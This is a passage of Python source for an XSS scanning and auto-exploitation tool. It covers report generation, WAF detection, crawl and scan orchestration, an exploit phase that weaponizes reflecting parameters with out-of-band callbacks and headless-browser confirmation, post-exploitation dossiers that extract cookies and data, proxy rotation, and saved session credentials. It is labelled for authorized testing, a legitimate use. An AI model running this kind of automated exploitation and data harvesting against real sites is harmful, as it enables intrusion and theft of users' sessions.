        log_ok(f"[+] CSV saved → {path}")
        if self.exploits:
            epath = path + ".exploits.csv"
            ecols = ['severity', 'confidence', 'verified', 'persisted', 'method', 'location', 'param',
                     'context', 'payload', 'poc_url', 'poc_file', 'curl', 'status', 'url', 'note']
            with open(epath, 'w', newline='', encoding='utf-8') as f:
                w = csv.DictWriter(f, fieldnames=ecols)
                w.writeheader()
                for e in self.sorted_exploits():
                    d = asdict(e)
                    d['dump'] = json.dumps(d.get('dump'))
                    w.writerow({c: d.get(c, "") for c in ecols})
            log_ok(f"[+] Exploit CSV saved → {epath}")

    def to_md(self, path: str):
        c = self.counts()
        ec = self.exploit_counts()
        lines = [
            f"# {APP_NAME} v{APP_VERSION} — Scan Report", "",
            f"- **Target:** {self.meta.get('target', 'n/a')}",
            f"- **Generated:** {time.ctime()}",
            f"- **Targets scanned:** {self.meta.get('targets', 'n/a')}",
            "",
            "## Summary", "",
            f"| High | Medium | Low | Info | Total |",
            f"|------|--------|-----|------|-------|",
            f"| {c['High']} | {c['Medium']} | {c['Low']} | {c['Info']} | {len(self.findings)} |",
            "",
        ]
        if self.exploits:
            lines += ["## Exploit PoCs", "",
                      f"**{len(self.exploits)} weaponized PoC(s)** "
                      f"(High {ec['High']} / Medium {ec['Medium']})", ""]
            for i, e in enumerate(self.sorted_exploits(), 1):
                lines += [
                    f"### {i}. [{e.severity}/{e.confidence}] {e.method} {e.location}:{e.param}",
                    "",
                    f"- **Context:** {e.context} · **Verified:** {e.verified} · **Persisted:** {e.persisted}",
                    f"- **Payload:** `{e.payload}`",
                    f"- **PoC URL:** {e.poc_url or '— (POST, see HTML file)'}",
                    f"- **PoC file:** `{e.poc_file or '—'}`",
                    f"- **curl:** `{e.curl}`",
                    f"- **Note:** {e.note}",
                ]
                if e.dump:
                    d = e.dump
                    lines += [
                        f"- **Dossier:** `{d.get('dir')}` — {d.get('size')} bytes, "
                        f"status {d.get('status')}, title “{d.get('title')}”",
                    ]
                    for name, vals in (d.get("extracted") or {}).items():
                        lines.append(f"  - `{name}`: {len(vals)} match(es), e.g. `{trim(vals[0], 90)}`")
                lines.append("")
        lines += ["## Findings", ""]
        if not self.findings:
            lines.append("_No reflections / XSS indicators found._")
        for i, f in enumerate(self.sorted_findings(), 1):
            lines += [
                f"### {i}. [{f.severity}/{f.confidence}] {f.method} {f.location}:{f.param}", "",
                f"- **URL:** {f.url}",
                f"- **Context:** {f.context} · **Reflected:** {f.reflected} · **Status:** {f.status}",
                f"- **Payload:** `{f.payload or '—'}`",
                f"- **Note:** {f.note}",
                "", "```", trim(f.evidence, 400), "```", "",
            ]
        write_atomic(path, "\n".join(lines))
        log_ok(f"[+] Markdown report saved → {path}")

    # ---------- HTML (self-contained) ----------
    def to_html(self, path: str):
        c = self.counts()
        ec = self.exploit_counts()
        esc = html.escape
        css = """
<style>
:root{--bg:#0b1020;--panel:#11162a;--line:#2a3354;--txt:#e8eaf6;--muted:#9aa3c7}
*{box-sizing:border-box}
body{font-family:system-ui,-apple-system,Segoe UI,Roboto,Ubuntu,sans-serif;line-height:1.45;margin:0;padding:28px;background:var(--bg);color:var(--txt)}
h1{margin:0 0 4px}h2{margin:26px 0 10px;font-size:18px}.sub{color:var(--muted);margin:0 0 18px}
.cards{display:flex;gap:12px;flex-wrap:wrap;margin:0 0 18px}
.card{flex:1;min-width:120px;background:var(--panel);border:1px solid var(--line);border-radius:12px;padding:14px 16px}
.card .n{font-size:28px;font-weight:700}.card .l{color:var(--muted);font-size:13px;text-transform:uppercase;letter-spacing:.06em}
.bar{height:6px;border-radius:6px;margin-top:8px}
.controls{margin:0 0 14px;display:flex;gap:10px;flex-wrap:wrap}
input[type=text],select{background:#0a0f1e;color:var(--txt);border:1px solid var(--line);border-radius:8px;padding:9px 12px;font-size:14px}
input[type=text]{flex:1;min-width:240px}
table{width:100%;border-collapse:collapse;background:var(--panel);border-radius:12px;overflow:hidden}
th,td{border-bottom:1px solid var(--line);padding:9px 11px;text-align:left;vertical-align:top;font-size:14px}
th{background:#1a2238;position:sticky;top:0;cursor:default}
tr.detail td{background:#0c1226}
code,pre{background:#0a0f1e;padding:2px 5px;border-radius:5px;font-size:12.5px}
pre{white-space:pre-wrap;word-break:break-word;padding:10px}
.badge{display:inline-block;padding:2px 9px;border-radius:999px;font-size:12px;font-weight:700}
.High{background:#3a0d12;color:#ff6b81;border:1px solid #ff6b81}
.Medium{background:#3a2e0d;color:#ffd166;border:1px solid #ffd166}
.Low{background:#0d2a3a;color:#5bc0eb;border:1px solid #5bc0eb}
.Info{background:#1c2238;color:#9aa3c7;border:1px solid #4a5680}
.ok{background:#0d2a17;color:#5be38a;border:1px solid #5be38a}
.no{background:#2a0d0d;color:#ff9c9c;border:1px solid #ff9c9c}
a{color:#7aa2ff;word-break:break-all}
details summary{cursor:pointer;color:var(--muted)}
.foot{color:var(--muted);margin-top:18px;font-size:12px}
</style>
"""
        script = """
<script>
function applyFilter(){
  var q=document.getElementById('q').value.toLowerCase();
  var sev=document.getElementById('sev').value;
  document.querySelectorAll('tr.row').forEach(function(r){
    var t=r.getAttribute('data-text');var s=r.getAttribute('data-sev');
    var show=(q===''||t.indexOf(q)>-1)&&(sev===''||s===sev);
    r.style.display=show?'':'none';
    var d=r.nextElementSibling;
    if(d&&d.classList.contains('detail'))d.style.display=show?'':'none';
  });
}
</script>
"""
        rows = []
        for i, f in enumerate(self.sorted_findings(), 1):
            sev = esc(f.severity)
            sec = "".join(f"<div><b>{esc(k)}:</b> {esc(v)}</div>"
                          for k, v in (f.security_headers or {}).items())
            text_blob = esc(" ".join([f.url, f.param, f.payload or "", f.note, f.location, f.context]).lower())
            rows.append(f"""
<tr class="row" data-sev="{sev}" data-text="{text_blob}">
  <td>{i}</td>
  <td><span class="badge {sev}">{sev}</span></td>
  <td>{esc(f.confidence)}</td>
  <td>{esc(f.method)}</td>
  <td>{esc(f.location)}</td>
  <td>{esc(f.param)}</td>
  <td>{esc(f.context)}</td>
  <td>{esc(f.reflected)}</td>
  <td>{esc(str(f.status))}</td>
  <td><code>{esc(trim(f.payload or '—', 60))}</code></td>
</tr>
<tr class="detail">
  <td colspan="10">
    <div><b>URL:</b> <a href="{esc(f.url)}" target="_blank" rel="noopener">{esc(f.url)}</a></div>
    <div><b>Note:</b> {esc(f.note)}</div>
    <details open><summary>Evidence</summary><pre>{esc(f.evidence)}</pre></details>
    {f'<details><summary>Response security headers</summary>{sec}</details>' if sec else ''}
  </td>
</tr>""")

        exp_rows = []
        for i, e in enumerate(self.sorted_exploits(), 1):
            sev = esc(e.severity)
            vcls = "ok" if e.verified == "browser-confirmed" else ("no" if e.verified.startswith("browser") else "Info")
            dump_html = ""
            if e.dump:
                d = e.dump
                ex_lines = "".join(
                    f"<div><b>{esc(name)}</b> ({len(vals)}): <code>{esc(trim(vals[0], 110))}</code></div>"
                    for name, vals in (d.get("extracted") or {}).items()
                )
                dump_html = (
                    f"<details open><summary>Dossier</summary>"
                    f"<div><code>{esc(d.get('dir') or '')}</code> · {esc(str(d.get('size')))} bytes · "
                    f"status {esc(str(d.get('status')))}</div>"
                    f"<div><b>Title:</b> {esc(d.get('title') or '')}</div>{ex_lines}</details>"
                )
            exp_rows.append(f"""
<tr class="row" data-sev="{sev}" data-text="{esc((e.url + ' ' + e.param + ' ' + e.payload).lower())}">
  <td>{i}</td>
  <td><span class="badge {sev}">{sev}</span></td>
  <td><span class="badge {vcls}">{esc(e.verified)}</span></td>
  <td>{'<span class="badge High">stored</span>' if e.persisted else '—'}</td>
  <td>{esc(e.method)}</td>
  <td>{esc(e.param)}</td>
  <td>{esc(e.context)}</td>
  <td><code>{esc(trim(e.payload, 70))}</code></td>
</tr>
<tr class="detail">
  <td colspan="8">
    <div><b>PoC:</b> {f'<a href="{esc(e.poc_url)}" target="_blank" rel="noopener">open</a>' if e.poc_url else esc(e.poc_file or '—')}</div>
    <div><b>Note:</b> {esc(e.note)}</div>
    <details><summary>curl</summary><pre>{esc(e.curl)}</pre></details>
    {dump_html}
  </td>
</tr>""")

        def bar(color):
            return f"<div class='bar' style='background:{color}'></div>"

        head = f"<title>{APP_NAME} v{APP_VERSION} Report</title>"
        exploit_section = ""
        if self.exploits:
            exploit_section = f"""
<h2>Exploit PoCs — {len(self.exploits)} (High {ec['High']} / Medium {ec['Medium']})</h2>
<table>
  <thead><tr><th>#</th><th>Sev</th><th>Verified</th><th>Stored</th><th>Method</th><th>Param</th><th>Ctx</th><th>Payload</th></tr></thead>
  <tbody>{''.join(exp_rows)}</tbody>
</table>"""

        body = f"""
<h1>{APP_NAME} <span style="color:#7aa2ff">v{APP_VERSION}</span></h1>
<p class="sub">Authorized testing only · Target: <b>{esc(str(self.meta.get('target','n/a')))}</b>
 · {esc(str(self.meta.get('targets','?')))} target(s) · Generated {time.ctime()}</p>
<div class="cards">
  <div class="card"><div class="l">High</div><div class="n" style="color:#ff6b81">{c['High']}</div>{bar('#ff6b81')}</div>
  <div class="card"><div class="l">Medium</div><div class="n" style="color:#ffd166">{c['Medium']}</div>{bar('#ffd166')}</div>
  <div class="card"><div class="l">Low</div><div class="n" style="color:#5bc0eb">{c['Low']}</div>{bar('#5bc0eb')}</div>
  <div class="card"><div class="l">Info</div><div class="n" style="color:#9aa3c7">{c['Info']}</div>{bar('#4a5680')}</div>
  <div class="card"><div class="l">Exploits</div><div class="n" style="color:#5be38a">{len(self.exploits)}</div>{bar('#5be38a')}</div>
  <div class="card"><div class="l">Total</div><div class="n">{len(self.findings)}</div>{bar('#7aa2ff')}</div>
</div>
{exploit_section}
<div class="controls">
  <input type="text" id="q" placeholder="Filter by URL, param, payload, note…" onkeyup="applyFilter()">
  <select id="sev" onchange="applyFilter()">
    <option value="">All severities</option>
    <option value="High">High</option><option value="Medium">Medium</option>
    <option value="Low">Low</option><option value="Info">Info</option>
  </select>
</div>
<table>
  <thead><tr><th>#</th><th>Severity</th><th>Conf.</th><th>Method</th><th>Loc</th><th>Param</th>
  <th>Ctx</th><th>Reflected</th><th>Status</th><th>Payload</th></tr></thead>
  <tbody>
  {''.join(rows) if rows else '<tr><td colspan="10">No findings</td></tr>'}
  </tbody>
</table>
<p class="foot">{APP_NAME} v{APP_VERSION} — heuristic results; manually confirm before reporting.</p>
"""
        doc = f"<!doctype html>\n<html lang='en'><head><meta charset='utf-8'>" \
              f"<meta name='viewport' content='width=device-width,initial-scale=1'>" \
              f"{head}{css}{script}</head><body>{body}</body></html>"
        write_atomic(path, doc)
        log_ok(f"[+] HTML report saved → {path}")

    # ---------- console ----------
    def print_exploits(self):
        if not self.exploits:
            return
        ec = self.exploit_counts()
        log_info("\n" + "═" * 64)
        log_ok(f"  EXPLOIT PoCs — {len(self.exploits)} weaponized "
               f"(High {ec['High']} / Medium {ec['Medium']})")
        log_info("═" * 64)
        with print_lock:
            for i, e in enumerate(self.sorted_exploits(), 1):
                sev = _c(f"{e.severity:<6}", SEVERITY_COLOR.get(e.severity, ""))
                store = _c("STORED", Fore.RED + Style.BRIGHT) if e.persisted else "      "
                print(f"  {i:>2}  {sev} {store} {e.verified:<18} {e.method:<6} {e.param:<14} "
                      f"{e.context:<14} {trim(e.payload, 40)}")
                if e.poc_url:
                    print(_c(f"      ↳ {e.poc_url}", Fore.BLUE))
                if e.poc_file:
                    print(_c(f"      ↳ {e.poc_file}", Fore.BLUE))
                if e.dump:
                    print(_c(f"      ↳ dossier {e.dump.get('dir')} "
                             f"({sum(len(v) for v in (e.dump.get('extracted') or {}).values())} extracted)", Fore.MAGENTA))
        log_info("═" * 64)

    def write_manifest(self, path: str):
        try:
            write_atomic(path, json.dumps({"target": self.meta.get("target"), "created": time.ctime(),
                                           "exploits": [asdict(e) for e in self.sorted_exploits()]}, indent=2))
            log_ok(f"[+] Exploit manifest saved → {path}")
        except Exception as e:
            log_warn(f"[exploit] Manifest write failed: {e}")

    def print_summary(self):
        c = self.counts()
        log_info("\n" + "═" * 64)
        log_info(f"  SCAN SUMMARY — {len(self.findings)} finding(s)")
        log_info("═" * 64)
        parts = [
            _c(f"High {c['High']}", SEVERITY_COLOR['High']),
            _c(f"Medium {c['Medium']}", SEVERITY_COLOR['Medium']),
            _c(f"Low {c['Low']}", SEVERITY_COLOR['Low']),
            _c(f"Info {c['Info']}", SEVERITY_COLOR['Info']),
        ]
        with print_lock:
            print("  " + "   ".join(parts))
            print()
        if not self.findings:
            log_warn("  No reflections / XSS indicators found.")
            return
        header = f"  {'#':>2}  {'SEV':<6} {'CONF':<9} {'METHOD':<6} {'LOC':<7} {'PARAM':<14} {'CTX':<5} {'REF':<10} URL"
        with print_lock:
            print(_c(header, Style.DIM + Fore.WHITE))
            for i, f in enumerate(self.sorted_findings(), 1):
                sev = _c(f"{f.severity:<6}", SEVERITY_COLOR.get(f.severity, ""))
                line = (f"  {i:>2}  {sev} {f.confidence:<9} {f.method:<6} {f.location:<7} "
                        f"{trim(f.param,14):<14} {f.context:<5} {f.reflected:<10} {trim(f.url, 60)}")
                print(line)
        log_info("═" * 64)


# --------------------------------------------------------------------------------------
# WAF check (header/marker scoring, not body substring guessing)
# --------------------------------------------------------------------------------------

WAF_HEADER_SIGNATURES = {
    "cf-ray": "Cloudflare",
    "cf-cache-status": "Cloudflare",
    "x-sucuri-id": "Sucuri",
    "x-sucuri-cache": "Sucuri",
    "x-akamai-transformed": "Akamai",
    "akamai-grn": "Akamai",
    "x-amzn-waf-action": "AWS WAF",
    "x-amz-cf-id": "CloudFront",
    "x-azure-ref": "Azure Front Door",
    "x-iinfo": "Imperva",
    "x-cdn": "CDN",
}

WAF_SERVER_SIGNATURES = ["cloudflare", "akamai", "sucuri", "incapsula", "imperva", "fastly", "cloudfront"]

WAF_BODY_SIGNATURES = [
    "cf-browser-verification", "attention required! | cloudflare", "just a moment...",
    "_incapsula_resource", "request unsuccessful. incapsula", "the requested url was rejected",
    "enable javascript and cookies to continue", "akamai reference",
]


def check_waf(session: SessionManager, url: str) -> bool:
    """Score header and error-page markers. A blog mentioning 'Cloudflare' scores low."""
    try:
        r = session.get(url)
    except requests.RequestException:
        log_warn("[waf] Check failed; proceeding anyway.")
        return False

    score = 0
    vendors: Set[str] = set()
    lower_headers = {k.lower(): v for k, v in r.headers.items()}

    for hk, vendor in WAF_HEADER_SIGNATURES.items():
        if hk in lower_headers:
            score += 2
            vendors.add(vendor)

    server = lower_headers.get("server", "").lower()
    for sig in WAF_SERVER_SIGNATURES:
        if sig in server:
            score += 2
            vendors.add(sig)

    body = r.text.lower()
    for sig in WAF_BODY_SIGNATURES:
        if sig in body:
            score += 1
            vendors.add(sig)

    if r.status_code in (403, 429, 503) and ("captcha" in body or "just a moment" in body):
        score += 2

    if score >= 2:
        log_warn(f"[waf] Likely WAF/CDN ({', '.join(sorted(vendors)) or 'generic'}, score {score})")
        return True
    log_verbose(f"[waf] No strong WAF signal (score {score}).")
    return False


# --------------------------------------------------------------------------------------
# Orchestration
# --------------------------------------------------------------------------------------

def build_targets(args: argparse.Namespace, session: SessionManager,
                  dom: bool = True, seed_visited: Optional[Iterable[str]] = None,
                  seed_targets: Optional[List[Target]] = None) -> Tuple[List[Target], List[Finding]]:
    targets: List[Target] = []
    extra: List[Finding] = []
    if args.crawl:
        log_info(f"[crawl] Crawling {args.url} (max_pages={args.max_pages}, depth={args.max_depth}, "
                 f"workers={args.concurrency})")
        crawler = Crawler(
            base_url=args.url, session=session,
            respect_robots=not args.ignore_robots,
            max_pages=args.max_pages, max_depth=args.max_depth,
            allow_external=args.allow_external, dom=dom,
            concurrency=args.concurrency, seed_visited=seed_visited,
        )
        targets.extend(crawler.crawl())
        extra.extend(crawler.dom_findings)
        if seed_targets:
            targets.extend(seed_targets)
        return targets, extra

    method = args.method.upper()
    query = urllib.parse.parse_qs(urllib.parse.urlsplit(args.url).query, keep_blank_values=True)
    body = urllib.parse.parse_qs(args.data, keep_blank_values=True) if args.data else {}

    params: Dict[str, str] = {k: (v[0] if v else "") for k, v in query.items()}
    if method == "GET":
        if body:
            # --data with GET: send it as query parameters instead of dropping it
            log_warn("[target] --data supplied with GET; sending it as query parameters")
            params.update({k: (v[0] if v else "") for k, v in body.items()})
        location = "query"
    else:
        params.update({k: (v[0] if v else "") for k, v in body.items()})
        location = "body"

    if not params and args.param:
        params[args.param] = ""

    targets.append(Target(url=args.url, method=method, params=params, location=location))
    return targets, extra


def exploit_candidates(targets: List[Target], reporter: Reporter, full: bool) -> List[Tuple[Target, str]]:
    """Parameters worth weaponizing. --full always yields at least one probe per target."""
    cands: List[Tuple[Target, str]] = []
    for t in targets:
        if full:
            names = list(t.params.keys()) or ["_"]
        else:
            names = list(t.reflecting_params)
            for f in reporter.findings:
                if f.url == t.url and f.severity in ("High", "Medium") and f.param not in names:
                    names.append(f.param)
        names = list(dict.fromkeys(names))
        if "_" in names:
            t.params.setdefault("_", "")   # keep PoC URL / curl builders consistent
        for p in names:
            cands.append((t, p))
    return cands


def run_exploit_phase(args: argparse.Namespace, targets: List[Target], reporter: Reporter,
                      scanner: Scanner, session: SessionManager, dumper: Optional[Dumper] = None) -> None:
    """Weaponize every parameter that showed a reflection (or all params with --full)."""
    cands = exploit_candidates(targets, reporter, args.full)
    if not cands:
        log_warn("[exploit] No reflecting parameter to weaponize "
                 "(use --full to force every parameter).")
        return

    log_info(f"[exploit] Auto-exploit on {len(cands)} parameter(s) "
             f"(callback: {args.callback or 'none'}, max/param: {args.max_exploits}, "
             f"persist: {args.persist_rounds if args.persist_check else 'off'})")

    engine = ExploitEngine(
        scanner=scanner, session=session, encode_mode=args.encode, callback=args.callback,
        exploit_dir=args.exploit_dir, max_per_param=args.max_exploits,
        write_files=not args.no_poc_files,
        persist_rounds=args.persist_rounds if args.persist_check else 0,
        persist_delay=args.persist_delay,
    )

    with concurrent.futures.ThreadPoolExecutor(max_workers=args.concurrency) as ex:
        futs = {ex.submit(engine.exploit, t, p): (t, p) for t, p in cands}
        for fut in tqdm(concurrent.futures.as_completed(futs), total=len(futs),
                        desc="Exploit", unit="param", disable=_verbosity < LVL_NORMAL):
            t, p = futs[fut]
            try:
                e = fut.result()
            except Exception as ex_:
                log_debug(f"[exploit] {p} crashed: {ex_}")
                continue
            if e and reporter.add_exploit(e):
                log_ok(_c(f"[POC:{e.severity}] {e.method} {e.location}:{e.param} ({e.context}) "
                          f"@ {trim(e.url, 60)}", SEVERITY_COLOR.get(e.severity, "")))
                if e.poc_url:
                    log_verbose(f"[exploit] PoC → {e.poc_url}")

    if not reporter.exploits:
        log_warn("[exploit] No payload survived; nothing weaponized.")
        return

    # Optional serial browser confirmation
    if args.verify_browser:
        log_info(f"[verify] Headless confirmation of {len(reporter.exploits)} PoC(s)…")
        verifier = BrowserVerifier(args.cookie)
        if verifier.start():
            for e in reporter.sorted_exploits():
                target_url = e.poc_url
                if not target_url and e.poc_file:
                    target_url = "file://" + os.path.abspath(e.poc_file)
                if not target_url:
                    e.verified = "browser-unavailable"
                    continue
                e.verified = verifier.verify(target_url)
                tag = _c(e.verified, Fore.GREEN if e.verified == "browser-confirmed" else Fore.YELLOW)
                log_verbose(f"[verify] {e.param}: {tag}")
            verifier.stop()
        else:
            for e in reporter.exploits:
                e.verified = "browser-unavailable"

    # Optional post-exploitation dossiers (serial, so we do not hammer the target)
    if dumper:
        log_info(f"[dump] Collecting {len(reporter.exploits)} dossier(s) → {dumper.outdir}")
        for idx, e in enumerate(reporter.sorted_exploits(), 1):
            tgt = next((t for t in targets if t.url == e.url and e.param in t.params), None)
            if not tgt:
                continue
            stem = f"{idx:03d}_{e.method}_{safe_slug(e.param)}_{hashlib.sha1(e.payload.encode()).hexdigest()[:8]}"
            d = dumper.dump(e, tgt, stem)
            if d:
                e.dump = {
                    "dir": d.dir, "files": d.files, "status": d.status, "final_url": d.final_url,
                    "title": d.title, "size": d.size, "truncated": d.truncated,
                    "counts": d.counts, "extracted": d.extracted, "cookie_names": d.cookie_names,
                }

    if not args.no_poc_files:
        reporter.write_manifest(os.path.join(args.exploit_dir, "manifest.json"))


def run_scan(args: argparse.Namespace, watch_seen: Optional[Tuple[Set[Tuple], Set[Tuple]]] = None):
    global _marker_prefix
    if getattr(args, "marker_prefix", None):
        _marker_prefix = args.marker_prefix

    # Proxies
    proxies = None
    if args.proxy_list:
        try:
            with open(args.proxy_list, 'r', encoding='utf-8') as f:
                pool = [ln.strip() for ln in f if ln.strip()]
            if pool:
                pick = random.choice(pool)
                proxies = {"http": pick, "https": pick}
                log_warn(f"[proxy] Using proxy pool ({len(pool)}); current: {pick}")
        except Exception as e:
            log_warn(f"[proxy] Failed to load proxy list: {e}")
    elif args.proxy:
        proxies = {"http": args.proxy, "https": args.proxy}
        try:
            requests.get("http://example.com", proxies=proxies, timeout=5)
            log_ok(f"[proxy] {args.proxy} OK")
        except Exception:
            log_warn("[proxy] Proxy failed. Disabling.")
            proxies = None

    uas = get_user_agents()
    payloads = get_xss_payloads(args.payload_file)   # raises PayloadFileError (no sys.exit)
    if args.max_payloads:
        payloads = payloads[: args.max_payloads]

    session = SessionManager(
        proxies=proxies, cookies=args.cookie, headers=args.header or [], uas=uas,
        timeout=args.timeout, rate=args.rate, retries=args.retries, backoff=args.backoff,
        pool=max(4, args.concurrency),
    )

    # Restore a saved session (auth material) before anything touches the target
    if args.session_file and os.path.exists(args.session_file) and (args.resume or args.load_session):
        try:
            with open(args.session_file, "r", encoding="utf-8") as f:
                blob = json.load(f)
            if blob.get("enc") == "b64":
                blob["headers"] = {k: base64.b64decode(v).decode() for k, v in (blob.get("headers") or {}).items()}
                blob["cookies"] = {k: base64.b64decode(v).decode() for k, v in (blob.get("cookies") or {}).items()}
            session.import_session(blob)
            log_ok(f"[session] Loaded auth material from {args.session_file}")
        except Exception as e:
            log_warn(f"[session] Could not load {args.session_file}: {e}")

    # OOB listener must be up before any payload carrying the callback is sent
    listener: Optional[OobListener] = None
    if args.listen:
        listener = OobListener(args.listen_host, args.listen_port, args.listen_log)
        if listener.start():
            if not args.callback:
                args.callback = listener.url
                log_info(f"[oob] --callback defaulted to {args.callback}")
        else:
            listener = None

    # Resume state
    state = StateStore(args.state_file, resume=args.resume) if args.state_file else None

    if not getattr(args, "no_waf_check", False):
        check_waf(session, args.url)

    dom_enabled = not getattr(args, "no_dom_scan", False)
    targets, extra_findings = build_targets(
        args, session, dom=dom_enabled,
        seed_visited=state.visited() if state else None,
        seed_targets=state.targets() if state else None,
    )
    if not targets and not extra_findings:
        log_warn("[!] No targets discovered. Nothing to scan.")
        if listener:
            listener.stop()
        return

    dumper = Dumper(args.dump_dir, None, args.dump_cookies, args.dump_match) if args.autodump else None

    meta = {
        "app": f"{APP_NAME} v{APP_VERSION}", "target": args.url, "targets": len(targets),
        "crawl": bool(args.crawl), "encode": args.encode, "payloads": len(payloads),
        "autoexploit": bool(args.autoexploit), "callback": args.callback,
        "autodump": bool(args.autodump), "persist": bool(args.persist_check),
        "started": time.ctime(),
    }
    reporter = Reporter(meta=meta)
    reporter.extend(extra_findings)
    if state:
        state.seed_reporter(reporter)
    # During crawl the crawler already DOM-scans every page, so don't repeat it per target.
    scanner = Scanner(session=session, encode_mode=args.encode, delay=args.delay,
                      dom=dom_enabled and not args.crawl)
    if dumper:
        dumper.scanner = scanner

    interrupted = False
    try:
        # ---- Phase 1: reflection discovery (+ DOM scan) ----
        log_info(f"[phase 1] Reflection discovery across {len(targets)} target(s)")
        with concurrent.futures.ThreadPoolExecutor(max_workers=args.concurrency) as ex:
            futs = {ex.submit(scanner.discover, t): t for t in targets}
            if args.test_headers:
                for t in targets:
                    futs[ex.submit(scanner.header_injection, t.url, t.method, t.params)] = t
            for fut in tqdm(concurrent.futures.as_completed(futs), total=len(futs),
                            desc="Reflect", unit="req", disable=_verbosity < LVL_NORMAL):
                reporter.extend(fut.result() or [])

        reflecting = [t for t in targets if t.reflecting_params]
        log_info(f"[phase 1] {len(reflecting)} target(s) showed reflections")

        # ---- Phase 2: targeted payload testing ----
        if args.exploit_only:
            log_info("[phase 2] Skipped (--exploit-only)")
        else:
            scope = targets if args.full else reflecting
            if not scope:
                log_warn("[phase 2] No reflecting parameters; skipping payload phase "
                         "(use --full to force-test every parameter).")
            else:
                jobs = []
                for t in scope:
                    pnames = (list(t.params.keys()) or ["_"]) if args.full \
                        else (t.reflecting_params or list(t.params.keys()) or ["_"])
                    if "_" in pnames:
                        t.params.setdefault("_", "")
                    for pname in pnames:
                        for pl in payloads:
                            jobs.append((t, pname, pl))
                log_info(f"[phase 2] Targeted payload testing — {len(jobs)} request(s)")

                stop_params: Set[Tuple[str, str]] = set()
                stop_lock = threading.Lock()

                def worker(job):
                    t, pname, pl = job
                    if args.stop_on_first:
                        with stop_lock:
                            if (t.url, pname) in stop_params:
                                return None
                    res = scanner.test_payload(t.url, t.method, pname, t.params, t.location, pl)
                    if res and args.stop_on_first and res.severity in ("High", "Medium"):
                        with stop_lock:
                            stop_params.add((t.url, pname))
                    return res

                with concurrent.futures.ThreadPoolExecutor(max_workers=args.concurrency) as ex:
                    futs = [ex.submit(worker, j) for j in jobs]
                    for fut in tqdm(concurrent.futures.as_completed(futs), total=len(futs),
                                    desc="Payloads", unit="case", disable=_verbosity < LVL_NORMAL):
                        res = fut.result()
                        if res and reporter.add(res):
                            col = SEVERITY_COLOR.get(res.severity, "")
                            log_ok(_c(f"[hit:{res.severity}] {res.method} {res.location}:{res.param} "
                                      f"({res.context}/{res.reflected}) @ {trim(res.url, 70)}", col))

        # ---- Phase 3: auto-exploit (+ optional persistence check, verify, dump) ----
        if args.autoexploit:
            run_exploit_phase(args, targets, reporter, scanner, session, dumper)
    except KeyboardInterrupt:
        interrupted = True
        log_warn("\n[!] Interrupted by user — saving partial results…")
    finally:
        meta["finished"] = time.ctime()
        meta["interrupted"] = interrupted
        if args.output:
            reporter.to_json(args.output)
        if args.csv:
            reporter.to_csv(args.csv)
        if args.md:
            reporter.to_md(args.md)
        if args.html:
            reporter.to_html(args.html)
        reporter.print_summary()
        reporter.print_exploits()

        if listener:
            log_info(f"[oob] {listener.hits} callback hit(s) recorded"
                     + (f" → {args.listen_log}" if args.listen_log else ""))
            listener.stop()

        if args.session_file and args.save_session:
            try:
                blob = session.export_session()
                blob["enc"] = "b64"
                blob["headers"] = {k: base64.b64encode(str(v).encode()).decode() for k, v in blob["headers"].items()}
                blob["cookies"] = {k: base64.b64encode(str(v).encode()).decode() for k, v in blob["cookies"].items()}
                write_atomic(args.session_file, json.dumps(blob, indent=2))
                log_ok(f"[session] Saved auth material → {args.session_file}")
            except Exception as e:
                log_warn(f"[session] Save failed: {e}")

        if state:
            state.capture_targets(targets)
            state.capture(reporter)

        # Watch mode: report only what is new since the previous cycle
        if watch_seen is not None:
            seen_f, seen_e = watch_seen
            new_f = [f for f in reporter.findings if f.key() not in seen_f]
            new_e = [e for e in reporter.exploits if e.key() not in seen_e]
            seen_f.update(f.key() for f in reporter.findings)
            seen_e.update(e.key() for e in reporter.exploits)
            log_info(f"[watch] Δ this cycle: {len(new_f)} finding(s), {len(new_e)} exploit(s)")
            for f in new_f[:20]:
                log_ok(_c(f"[NEW:{f.severity}] {f.method} {f.location}:{f.param} @ {trim(f.url, 60)}",
                          SEVERITY_COLOR.get(f.severity, "")))
            for e in new_e[:20]:
                log_ok(_c(f"[NEW-POC:{e.severity}] {e.method} {e.location}:{e.param} "
                          f"{'STORED ' if e.persisted else ''}@ {trim(e.url, 60)}",
                          SEVERITY_COLOR.get(e.severity, "")))


# --------------------------------------------------------------------------------------
# Interactive wizard
# --------------------------------------------------------------------------------------

def _ask(prompt: str, default: Optional[str] = None) -> str:
    suffix = f" {_c('[' + default + ']', Style.DIM)}" if default else ""
    try:
        val = input(_c(f"  ? ", Fore.MAGENTA + Style.BRIGHT) + f"{prompt}{suffix}: ").strip()
    except EOFError:
        log_warn("\n[!] EOF on stdin — aborting wizard.")
        raise KeyboardInterrupt("EOF received")
    return val or (default or "")


def _ask_bool(prompt: str, default: bool = False) -> bool:
    d = "Y/n" if default else "y/N"
    val = _ask(f"{prompt} ({d})", "").lower()
    if not val:
        return default
    return val in ("y", "yes", "1", "true")


def _ask_choice(prompt: str, choices: List[str], default: str) -> str:
    val = _ask(f"{prompt} ({'/'.join(choices)})", default).lower()
    return val if val in choices else default


def _ask_int(prompt: str, default: int, minimum: int = 0) -> int:
    raw = _ask(prompt, str(default))
    try:
        return max(minimum, int(raw))
    except (TypeError, ValueError):
        log_warn(f"  '{raw}' is not an integer; using {default}")
        return default


def _ask_float(prompt: str, default: float, minimum: float = 0.0) -> float:
    raw = _ask(prompt, str(default))
    try:
        return max(minimum, float(raw))
    except (TypeError, ValueError):
        log_warn(f"  '{raw}' is not a number; using {default}")
        return default


def run_wizard() -> argparse.Namespace:
    a = default_args()
    print(_c("\n  ── Interactive Wizard ──────────────────────────────────", Fore.MAGENTA + Style.BRIGHT))
    print(_c("  Press Enter to accept the [default]. Ctrl-C / Ctrl-D to abort.\n", Style.DIM))

    a.url = normalize_url(_ask("Target URL (e.g. https://site.tld/search?q=1)"))
    while not a.url:
        log_err("  A target URL is required.")
        a.url = normalize_url(_ask("Target URL"))

    a.crawl = _ask_bool("Crawl the site to discover URLs & forms?", default=False)
    if a.crawl:
        a.max_pages = _ask_int("Max pages to crawl", a.max_pages, minimum=1)
        a.max_depth = _ask_int("Max crawl depth", a.max_depth, minimum=0)
        a.ignore_robots = _ask_bool("Ignore robots.txt?", default=False)
        a.allow_external = _ask_bool("Follow external domains?", default=False)
    else:
        a.method = _ask_choice("HTTP method", ["get", "post"], "get").upper()
        if a.method == "POST":
            a.data = _ask("POST body (a=b&c=d), or leave blank", "") or None
        elif "?" not in a.url and not a.data:
            a.param = _ask("Parameter name to test", a.param)

